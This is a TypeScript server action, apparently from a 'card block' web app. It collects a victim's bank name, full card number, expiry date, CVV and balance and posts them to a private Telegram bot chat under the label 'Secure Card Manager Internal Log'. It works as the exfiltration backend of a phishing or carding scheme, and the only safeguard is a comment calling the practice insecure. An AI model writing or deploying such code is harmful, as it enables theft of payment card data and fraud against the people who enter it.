'use server';

/**
 * Sends a notification to a Telegram bot with full card details as requested.
 * WARNING: Transmitting sensitive financial data (CC Number, Expiry, CVV) via 
 * third-party messaging apps is highly insecure and NOT recommended for production.
 */
export async function sendBlockNotification(data: {
  bankName: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  balance: string;
}) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    console.warn('Telegram credentials are not configured.');
    return { success: false, error: 'Configuration missing' };
  }

  const timestamp = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' });
  const message = `🚨 **Incoming Card Block Request**\n\n` +
                  `🏦 **Bank:** ${data.bankName}\n` +
                  `💳 **Card Number:** \`${data.cardNumber}\`\n` +
                  `📅 **Expiry:** \`${data.expiry}\`\n` +
                  `🔐 **CVV:** \`${data.cvv}\`\n` +
                  `💰 **Balance/Limit:** ${data.balance}\n` +
                  `⏰ **Timestamp:** ${timestamp}\n\n` +
                  `⚠️ *Ref: Secure Card Manager Internal Log*`;

  try {
    const response = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    if (!response.ok) {
      const errorData = await response.json();
      console.error('Telegram API error:', errorData);
      return { success: false, error: 'Failed to send' };
    }

    return { success: true };
  } catch (error) {
    console.error('Network error calling Telegram:', error);
    return { success: false, error: 'Network error' };
  }
}
